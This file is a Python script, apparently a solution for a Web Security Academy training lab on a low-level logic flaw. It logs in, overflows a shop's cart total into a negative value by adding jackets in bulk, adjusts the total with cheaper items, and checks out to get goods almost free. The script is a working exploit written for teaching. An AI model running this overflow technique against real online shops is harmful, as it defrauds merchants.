# python business_logic_solution_4.py -t https://0aeb0006031631898019d646007900c0.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time

class BusinessLogicExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.session = httpx.Client(
            http2=True, timeout=30, verify=False, proxy=proxy, follow_redirects=False
        )

    def extract_csrf_token(self, html_text):
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        return match[0] if match else None

    def login(self, username, password):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)
        data = {"username": username, "password": password, "csrf": csrf_token}
        res = self.session.post(login_url, data=data)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def add_to_cart(self, product_id, quantity):
        add_to_cart_url = f"{self.url}/cart"
        data = {"productId": product_id, "redir": "CART", "quantity": quantity}
        res = self.session.post(add_to_cart_url, data=data)
        return res

    def get_items(self, follow_redirects=False):
        get_items_url = f"{self.url}/"
        res = self.session.get(get_items_url, follow_redirects=follow_redirects)
        print(f"[*] GET / → {res.status_code}")
        return res

    def get_cart_total(self):
        res = self.session.get(f"{self.url}/cart")
        match = re.search(r'(?<=<th>Total:</th>)\s*\n*<th>(.*)(?=</th>)', res.text)
        if match:
            total_str = match.group(1).replace('$', '').replace(',', '')
            print(f"[DEBUG]: {match.group(1)}")
            print(f"[DEBUG]: {float(total_str)}")
            return float(total_str)
        return None

    def checkout(self, follow_redirects=False):
        res_get_cart = self.session.get(f"{self.url}/cart")
        csrf_token = self.extract_csrf_token(res_get_cart.text)
        if not csrf_token:
            print("[-] Cannot find CSRF token for checkout")
            return None
        res = self.session.post(f"{self.url}/cart/checkout", data={"csrf": csrf_token}, follow_redirects=follow_redirects)
        print(f"[*] POST /cart/checkout → {res.status_code}")
        return res

def main():
    parser = argparse.ArgumentParser(description="Lab: Low-level logic flaw")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = BusinessLogicExploit(args.target, args.username, args.password, args.proxy)

    # 1. Login
    print(f"\n[*] STEP 1: Login")
    if exploit_bot.login(exploit_bot.username, exploit_bot.password).status_code != 302:
        print("[-] Login failed")
        return

    # 2. Lấy giá sản phẩm
    print("\n[*] STEP 2: Fetch product prices")
    res_get_items = exploit_bot.get_items(follow_redirects=True)
    matches = re.findall(r'(?<=\$)(\d+\.\d{2})\s*\n\s*<a class="button" href="/product\?productId=(\d+)">View details</a>', res_get_items.text, re.DOTALL)      
    products = {}
    for price, pid in matches:
        products[int(pid)] = float(price)

    for pid in sorted(products):
        print(f"  id={pid:<3} ${products[pid]}")

    jacket_price = products[1]
    filler_id_max = max((pid for pid in products if pid != 1), key=lambda x: products[x])
    filler_price_max = products[filler_id_max]
    filler_id_min = min((pid for pid in products if pid != 1), key=lambda x: products[x])
    filler_price_min = products[filler_id_min]
    print(f"[+] Jacket price: ${jacket_price}")
    print(f"[+] Filler product max price (id={filler_id_max}): ${filler_price_max}")
    print(f"[+] Filler product min price (id={filler_id_min}): ${filler_price_min}")

    # 3. Làm tràn số nguyên: Thêm áo (id=1) với quantity=99 cho đến khi tổng giá âm
    print("\n[*] STEP 3: Trigger integer overflow (adding jackets)")
    for i in range(500):
        exploit_bot.add_to_cart(1, 99)
        if (i + 1) % 10 == 0:
            total = exploit_bot.get_cart_total()
            if total is not None:
                print(f"  Request {i+1}: total = ${total}")
                if total < 0:
                    if -900000 < total < 0:
                        print(f"[+] Overflow triggered! Total is negative: ${total}")
                        break
    else:
        print("[-] Could not trigger overflow")
        return

    # 4. Tinh chỉnh tổng giá về khoảng [0, 100] bằng sản phẩm rẻ
    while True:
        total = exploit_bot.get_cart_total()
        if total is None:
            print("[-] Cannot get cart total")
            return
        print(f"  Current total: ${total}")
        if 0 <= total <= 100:
            print(f"[+] Total is in range: ${total}")
            break
        
        if total < 0:
            if -3000 < total < 0:
                # Nếu total nằm trong khoảng -1000 < total < 0, thêm 1 sản phẩm để tinh chỉnh
                qty = 5
                print(f"[+] Adding {qty} x id={filler_id_min} to increase total")
                exploit_bot.add_to_cart(filler_id_min, qty)
            else:
                # Nếu total <= -1000, thêm 10 sản phẩm để tăng tốc
                qty = 10
                print(f"[+] Adding {qty} x id={filler_id_max} to increase total")
                exploit_bot.add_to_cart(filler_id_max, qty)

    # 5. Checkout
    print("\n[*] STEP 5: Checkout")
    res = exploit_bot.checkout(follow_redirects=True)
    if res and "Congratulations, you solved the lab!" in res.text:
        print("[*] Solved lab!")
    else:
        print("[-] Failed to solve lab. Check the response.")

if __name__ == "__main__":
    main()